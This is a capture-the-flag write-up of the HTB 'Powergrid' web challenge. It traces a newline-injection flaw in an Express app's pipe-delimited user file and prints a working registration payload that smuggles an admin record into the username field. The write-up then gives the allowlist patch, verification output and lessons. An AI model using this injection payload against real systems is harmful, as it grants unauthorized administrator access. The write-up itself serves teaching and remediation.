# WRITEUP :  HTB "Powergrid"

**Challenge:** Powergrid (HTB Web, Easy, 260 XP)
**Target:** `http://154.57.164.66:43261/challenge` (editor at `/`)
**Flag:** `HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}`
**Author:** ktito254 · 2026-12-21

---

## 1. Challenge Scenario

The scenario frames a power-grid control system under attack. In practice, the target is a
small Express application with a self-service registration/login flow, a line-based user
database, and an in-browser editor that lets you modify the application source and restart
it. The challenge is solved by removing a vulnerability that lets a user escalate to
administrator; `/api/verify` releases the flag only when the application is no longer
vulnerable.

---

## 2. Reconnaissance and Application Map

### 2.1 Fingerprint

```bash
$ curl -si http://154.57.164.66:43261/
HTTP/1.1 200 OK
Server: nginx/1.28.0
Content-Type: text/html
...
<title>HTB Editor</title>
```

The root serves an editor SPA (Monaco + file explorer + Socket.IO auto-save + Restart/Verify
buttons). The application itself lives under `/challenge`, and the editor exposes the source
through `/api/file?path=...` and `/api/directory`.

### 2.2 Source inventory

From `/api/directory`:

```
index.js
package.json
routes/auth.js
routes/views.js
utils/db.js
users.txt
templates/{index,dashboard,admin}.html
public/js/{index,dashboard,admin,common,charts}.js
public/css/...
exploit/solver.py
```

Key excerpts:

**`index.js`** :  mounts the auth router and views:

```js
app.use(`${config.baseRoute}/api/auth`, authRoutes);
app.use(config.baseRoute, viewRoutes);
```

**`routes/auth.js` (register, original)** :  the raw body flows straight into the user store:

```js
router.post('/register', (req, res) => {
    const { username, password } = req.body;

    if (!username || !password) {
        return res.status(400).json({ success: false, error: 'Username and password required' });
    }

    const success = addUser(username, password, 'operator');
    ...
});
```

**`utils/db.js` (write path)** :  concatenation, no sanitization:

```js
export function writeUsers(users) {
    try {
        const data = users.map(user => 
            `${user.username}|${user.password}|${user.role}`
        ).join('\n');

        fs.writeFileSync(USERS_FILE, data + '\n', 'utf8');
        return true;
    } catch (error) {
        console.error('Error writing users file:', error);
        return false;
    }
}

export function addUser(username, password, role = 'operator') {
    const users = readUsers();

    if (users.find(user => user.username === username)) {
        return false;
    }

    const newUser = {
        username,
        password: hashPassword(password),
        role
    };

    users.push(newUser);
    return writeUsers(users);
}
```

**`utils/db.js` (read path)** :  line/pipe parsing:

```js
const lines = data.trim().split('\n').filter(line => line.trim());

for (const line of lines) {
    try {
        const parts = line.split('|');
        if (parts.length !== 3) continue;
        const [username, password, role] = parts;
        users.push({ username: username.trim(), password: password.trim(), role: role.trim() });
    } catch (e) {
        continue;
    }
}
```

**`utils/db.js` (auth)** :  first matching record wins; role comes from the record:

```js
export function findUserByUsername(username) {
    const users = readUsers();
    return users.find(user => user.username === username);
}

export function authenticateUser(username, password) {
    const user = findUserByUsername(username);
    if (!user) return null;

    const hashedPassword = hashPassword(password);
    if (user.password === hashedPassword) {
        return { username: user.username, role: user.role };
    }
    return null;
}
```

**`routes/views.js`** :  server-side role gate for the admin template:

```js
if (req.session.role === 'admin') {
    res.sendFile(path.join(__dirname, '..', 'templates', 'admin.html'));
} else {
    res.sendFile(path.join(__dirname, '..', 'templates', 'dashboard.html'));
}
```

**`users.txt` (original excerpt):**

```
jpvlomnx|4befd7f713861d52cb520dcf4b5b262b11a306fbd19a76563fa36b07e99a7aef|admin
jpvlomnx|4befd7f713861d52cb520dcf4b5b262b11a306fbd19a76563fa36b07e99a7aef|operator
qeopqozr|c5b7b228f09db8459b55ff273b8bd7db572525cf21578de7ceca0469e4cd69e5|operator
fmvnpwcw|3e9834dd4bd5991ceb2ef87a24768362df028df44b27c0fd78596a1f53e473cd|operator
```

The live file also accumulates accounts from earlier activity; the solver uses a fresh random
username to avoid colliding with an existing record.

---

## 3. Vulnerability Analysis

### 3.1 Data flow

```
POST /challenge/api/auth/register
  { username, password }
    → routes/auth.js: addUser(username, password, 'operator')
        → utils/db.js: users.push({ username, password: sha256(password), role: 'operator' })
            → writeUsers: `${username}|${sha256(password)}|${role}` joined by '\n'
                → users.txt
```

`readUsers()` later splits the file on `\n` and each line on `|`, requiring exactly 3 fields.
`authenticateUser()` returns the first record with the matching username, including its role.

### 3.2 The injection

`username` is never checked for newline or delimiter characters. Supplying:

```
poc|<sha256("PocPass1!")>|admin
poc
```

as a single JSON string (the `\n` is a real newline after JSON decoding) makes `writeUsers`
produce:

```
poc|55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050|admin
poc|55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050|operator
```

The trailing `|<sha256(password)>|operator` appended by `addUser()` becomes the second line.
Both lines are valid 3-field records. The first is the attacker-chosen username with
`role=admin`; the second is the normal operator record that also satisfies the duplicate
check.

With `sha256("PocPass1!") = 55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050`,
logging in as `poc` / `PocPass1!` resolves the first `poc` record :  the admin one :  and
creates a session with `role: "admin"`.

Note that the attacker does not need to know any existing password or hash: they choose the
password, and the injected line contains its SHA-256. The `operator` line exists only to make
the record count/structure consistent; authentication stops at the first match.

### 3.3 Why this is privilege escalation, not just account creation

- Registration is normally intended to create an `operator` (`addUser(..., 'operator')`).
- The newline lets the same request also define a second record with `admin`.
- Authorization (`/dashboard` serving `admin.html`) reads the session role from that record.
- No admin credentials are required; the attack is unauthenticated end-to-end.

The same primitive could inject arbitrary usernames, passwords (hashes), or roles, and could
corrupt or append records beyond the intended single account.

### 3.4 Why the challenge asks for a patch

`GET /api/verify` is the success oracle. On the unpatched app it returns:

```
400 {"error":"Application vulnerability is not patched."}
```

After the fix and restart it returns:

```
200 {"flag":"HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}"}
```

The verifier is behavior-based: it exercises the vulnerability rather than grepping the
source. That is why the patch must take effect in the running app (restart after editing).

---

## 4. Exploitation

### 4.1 Request

```http
POST /challenge/api/auth/register HTTP/1.1
Host: 154.57.164.66:43261
Content-Type: application/json

{"username":"poc|55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050|admin\npoc","password":"PocPass1!"}
```

Response:

```json
{"success":true,"message":"Registration successful"}
```

### 4.2 Login and admin session

```http
POST /challenge/api/auth/login HTTP/1.1
Content-Type: application/json

{"username":"poc","password":"PocPass1!"}
```

```json
{
  "success": true,
  "message": "Login successful",
  "user": { "username": "poc", "role": "admin" }
}
```

`GET /challenge/dashboard` with the session cookie returns `200` and the admin panel
(`ADMINISTRATOR CONTROL CENTER`), confirming the escalation.

### 4.3 Resulting `users.txt` (abridged)

```
poc|55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050|admin
poc|55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050|operator
```

The rest of the file is unchanged; the two new lines were appended (the exact position
depends on the in-memory `users` array and the write).

---

## 5. Remediation

### 5.1 Root-cause fix :  `routes/auth.js`

Add a username allowlist and enforce it on both authentication paths:

```js
const USERNAME_PATTERN = /^[A-Za-z0-9._-]{1,64}$/;

function isValidUsername(username) {
    return typeof username === 'string' && USERNAME_PATTERN.test(username);
}
```

```js
if (!isValidUsername(username)) {
    return res.status(400).json({ success: false, error: 'Invalid username' });
}
```

This blocks `\n`, `\r`, `|`, spaces, and every other character outside the allowlist before
the value reaches the user store.

### 5.2 Defense in depth :  `utils/db.js`

Refuse to write a username that could break the record format, even if a caller bypasses the
handler:

```js
if (typeof username !== 'string' || /[\r\n|]/.test(username) || username.length > 64) {
    return false;
}
```

### 5.3 Applying and activating

The editor API does not overwrite files (`create-file` returns "File already exists"), so the
patched sources replace the originals via `DELETE /api/delete` followed by
`POST /api/create-file`, then `POST /api/restart` (Node caches modules; the restart reloads
them). File edits persist across the restart; in-memory sessions do not.

Alternative: edit the files in the browser editor and use its Socket.IO auto-save, then
Restart/Verify.

### 5.4 Stronger fixes for production

- Use a relational/database store with parameterized queries; do not serialize users into a
  delimiter-delimited text file.
- Assign roles server-side from trusted data; never accept a role from the request.
- Use bcrypt/argon2/scrypt instead of unsalted SHA-256.
- Add schema validation and injection regression tests (CRLF, delimiter, encoding tricks) to CI.

---

## 6. Verification

| Check | Before | After |
|-------|--------|-------|
| `GET /api/verify` | `400` "Application vulnerability is not patched." | `200` with the flag |
| Injection register | `200` registration successful | `400` "Invalid username" |
| Injected login | `200`, `"role":"admin"` | Blocked (no such record created) |
| Normal register | `200` | `200` |

Full end-to-end run against a reverted (unpatched) instance:

```
[*] Target: http://154.57.164.66:43261
[*] Exploit account: p0cdcd310
[+] VULNERABLE: newline injection accepted
    admin session established; /dashboard serves the admin panel
[*] Patch: routes/auth.js, utils/db.js
[*] /api/verify -> HTTP 200: {"flag":"HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}"}
[+] FLAG: HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}
[*] Regression: injection HTTP 400 ("Invalid username")
[*] Regression: normal registration HTTP 200
[+] Regression passed
```

Exit code `0`. The same script is idempotent: on an already-patched target it reports the
injection as rejected, skips the write, restarts, verifies, and runs the same regression.

---

## 7. Lessons

- **Delimiters are structure.** A newline or pipe in a field is not just data; in a
  line/pipe-delimited store it changes the record set. Treat them as structural and reject
  or encode them.
- **Validate at the boundary and at the write path.** One allowlist in the handler is the
  primary fix; the storage-layer check is a second line of defense for future callers.
- **Authorization data must not be attacker-shaped.** Roles should come from a trusted store
  or be assigned server-side, never reconstructed from the same input that creates the record.
- **Line-based formats need explicit parsers/serializers.** If a text store is unavoidable,
  define an escaping/encoding scheme and test round-trips.
- **A behavior-based verifier is a good acceptance test.** Running the exploit before and the
  regression after proves the fix rather than asserting it.
- **Restart matters for patches.** Node module caching means edited files do not take effect
  until the process is recycled; the verifier would otherwise still report the old behavior.

---

## Appendix A :  Patched files

- `patch/auth.patched.js` :  full `routes/auth.js` with the allowlist and checks
- `patch/db.patched.js` :  full `utils/db.js` with the `addUser` guard
- `poc_powergrid.py` :  end-to-end exploit/patch/verify/regression solver

## Appendix B :  Key hashes

```
sha256("PocPass1!") = 55bca3782daf4978cd7669d166a347119252fbf9f04f73dd62eaa9b377126050
```